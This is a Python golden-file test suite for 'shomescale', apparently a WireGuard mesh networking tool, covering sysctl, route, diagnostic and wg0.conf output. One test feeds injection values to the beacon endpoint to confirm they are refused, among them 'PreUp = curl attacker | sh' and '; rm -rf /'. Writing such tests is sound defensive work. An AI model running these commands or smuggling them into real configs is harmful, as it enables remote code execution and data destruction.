"""shomescale S1 tests: golden files for generated artefacts (§8 L1)."""

import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.dirname(__file__))

import shomescale_net
from client_routes import RouteManager
from fake_net import FakeNet
from golden_files import assert_golden
from test_net_snapshot import seed  # noqa: F401  (reuse the seeded state)


FIXED_SYSCTL = {
    "net.ipv4.ip_forward": "1",
    "net.ipv4.conf.all.src_valid_mark": "1",
    "net.ipv4.conf.all.rp_filter": "2",
    "net.ipv4.conf.default.rp_filter": "0",
    "net.ipv4.conf.wg0.rp_filter": "0",
    "net.ipv4.conf.wg-exit0.rp_filter": "0",
    "net.ipv4.conf.all.send_redirects": "0",
    "net.ipv4.conf.default.send_redirects": "0",
}


def test_golden_sysctl_file():
    assert_golden("90-shomescale.conf",
                  shomescale_net.render_sysctl_file(FIXED_SYSCTL))


def test_golden_snapshot_manifest(tmp_path):
    fake = FakeNet()
    seed(fake)
    base = str(tmp_path / "snap")
    os.makedirs(base)
    snap = shomescale_net.snapshot(base=base, runner=fake.run, ts="FIXED")
    manifest_lines = []
    for name in sorted(os.listdir(snap)):
        if name == "meta.json":
            continue
        with open(os.path.join(snap, name), "rb") as f:
            digest = shomescale_net._sha256(f.read())
        manifest_lines.append("%s %s" % (name, digest))
    assert_golden("snapshot-manifest", "\n".join(manifest_lines) + "\n")


def test_golden_route_command_sequence():
    """The exact kernel commands the manager emits for a fixed scenario."""
    fake = FakeNet()
    fake.add_route("100.64.0.0/24", dev="wg0", protocol="kernel",
                   scope="link", prefsrc="100.64.0.1")
    fake.add_route("100.64.0.9/32", dev="wg0", protocol="static")   # stale
    mgr = RouteManager(runner=fake.run)
    mgr.set_desired([
        {"name": "a", "internal_ip": "100.64.0.2", "allowed_ips": "100.64.0.2/32"},
        {"name": "r", "internal_ip": "100.64.0.3",
         "allowed_ips": "100.64.0.3/32", "approved_routes": "10.9.0.0/24"},
    ], features={"subnet_routing": True})
    mgr.reconcile()
    cmds = [" ".join(c) for c in fake.calls if c[0] == "ip"
            and c[1:2] == ["route"] and c[2] in ("replace", "del")]
    assert_golden("route-commands", "\n".join(cmds) + "\n")


def test_golden_diag_text(tmp_path):
    fake = FakeNet()
    fake.add_route("100.64.0.0/24", dev="wg0", protocol="kernel",
                   scope="link", prefsrc="100.64.0.7")
    fake.add_route("100.64.0.5/32", dev="wg0", protocol="static")
    conf = "[Peer]\nAllowedIPs = 100.64.0.1/32\n[Peer]\nAllowedIPs = 100.64.0.5/32\n"
    from client_routes import route_diff
    d = route_diff(conf, runner=fake.run)
    text = "missing: %s\nextra: %s\n" % (d["missing"], d["extra"])
    assert_golden("diag-route-diff", text)


# ---------------------------------------------------------------------------
# S4: wg0.conf golden including the observer-beacon peer (§4.4.2 artefact)
# ---------------------------------------------------------------------------

NAT_CONFIG = {
    "name": "node-a", "internal_ip": "100.64.0.1",
    "privkey": "A" * 43 + "=", "listen_port": 51820,
    "local_ip": "192.168.35.5",
}

NAT_PEERS = [
    {"name": "node-b", "pubkey": "B" * 43 + "=", "endpoint": "203.0.113.5:51820",
     "local_endpoint": "10.0.0.10:51820", "internal_ip": "100.64.0.2",
     "allowed_ips": "100.64.0.2/32", "nat_type": "eim",
     "observed_endpoint": "198.51.100.77:40123"},
    {"name": "node-lan", "pubkey": "C" * 43 + "=", "endpoint": "203.0.113.6:51820",
     "local_endpoint": "192.168.35.10:51820", "internal_ip": "100.64.0.3",
     "allowed_ips": "100.64.0.3/32"},
]


def _render(nat):
    from client_wireguard import generate_conf
    return generate_conf(NAT_CONFIG, NAT_PEERS, include_interface=True,
                         subnet="192.168.35.0/24", nat=nat)


def test_golden_wg0_conf_with_beacon():
    """nat_traversal ON: observed aim on the WAN peer, LAN peer untouched,
    observer beacon appended."""
    nat = {"beacon_endpoint": "relay.example:3478",
           "aims": {"node-b": "198.51.100.77:40123"}}
    assert_golden("wg0-with-beacon", _render(nat))


def test_beacon_endpoint_canonicalised_or_refused():
    """F-4 (t_f7bba1a6): the beacon Endpoint is canonicalised at emission;
    anything that could forge a wg-quick line is refused (block omitted),
    never interpolated raw."""
    from client_wireguard import beacon_conf

    # canonical IPv4 and strict hostname forms pass
    block = beacon_conf("198.51.100.9:3478")
    assert block and "Endpoint = 198.51.100.9:3478" in block
    block = beacon_conf("relay.example:3478")
    assert block and "Endpoint = relay.example:3478" in block
    # injection attempts refused -> None
    for evil in ("evil:3478\nPreUp = curl attacker | sh",
                 "relay.example:3478; rm -rf /",
                 "relay.example:99999",
                 "", None, 12345, "no-port"):
        assert beacon_conf(evil) is None, evil
    # generate_conf omits the beacon block entirely on a bad endpoint,
    # peers untouched
    conf = _render({"beacon_endpoint": "evil:1\nPreUp = id", "aims": {}})
    assert "beacon" not in conf.lower()
    assert "PreUp" not in conf
    assert "[Peer]" in conf  # real peers still rendered


def test_golden_wg0_conf_flag_off_unchanged():
    """nat_traversal OFF: byte-identical to the pre-S4 rendering."""
    from client_wireguard import generate_conf
    legacy = generate_conf(NAT_CONFIG, NAT_PEERS, include_interface=True,
                           subnet="192.168.35.0/24")
    assert legacy == _render(None)          # nat=None changes nothing
    assert "beacon" not in legacy.lower()


# ---------------------------------------------------------------------------
# S4b: ``shomescale diag`` connection ladder (per-peer tier + evidence)
# ---------------------------------------------------------------------------

DIAG_LADDER_SNAPSHOT = {
    "node-a": {
        "state": "RELAY_TLS", "aim": "RELAY_TLS",
        "aim_endpoint": "198.51.100.2:51820",
        "ladder": ["LAN_DIRECT", "OBSERVED_DIRECT", "RELAY_TLS"],
        "fails": 0, "cooldown": 60.0,
        "evidence": {"tier": "RELAY_TLS", "assumed": False,
                     "last_handshake_age": 12.0, "rx_bytes": 45678,
                     "endpoint": "198.51.100.2:51820",
                     "consecutive_failures": 0},
        "last_transition": {"kind": "promote", "from": "BLOCKED",
                            "to": "RELAY_TLS", "ts": 1797000000.0},
        "netcheck": None,
    },
    "node-b": {
        "state": "OBSERVED_DIRECT", "aim": "LAN_DIRECT",
        "aim_endpoint": "192.168.35.9:51820",
        "ladder": ["LAN_DIRECT", "OBSERVED_DIRECT", "RELAY_TLS"],
        "fails": 1, "cooldown": 120.0,
        "evidence": {"tier": "OBSERVED_DIRECT", "assumed": False,
                     "last_handshake_age": 3.0, "rx_bytes": 1234,
                     "endpoint": "71.1.1.1:40000",
                     "consecutive_failures": 1},
        "last_transition": {"kind": "promote", "from": "RELAY_TLS",
                            "to": "OBSERVED_DIRECT", "ts": 1797000120.0},
        "netcheck": None,
    },
    "node-c": {
        "state": "BLOCKED", "aim": "RELAY_TLS",
        "aim_endpoint": "203.0.113.5:51820",
        "ladder": ["RELAY_TLS"],
        "fails": 3, "cooldown": 60.0,
        "evidence": {"tier": "BLOCKED", "assumed": False,
                     "last_handshake_age": None, "rx_bytes": 0,
                     "endpoint": None, "consecutive_failures": 3},
        "last_transition": {"kind": "exhausted", "from": "RELAY_TLS",
                            "to": "BLOCKED", "ts": 1797000240.0},
        "netcheck": None,
    },
}


def test_golden_diag_path_ladder():
    """diag's per-peer ladder block: tier + evidence for every peer."""
    from client_path import render_ladder
    assert_golden("diag-path-ladder",
                  render_ladder(DIAG_LADDER_SNAPSHOT) + "\n")
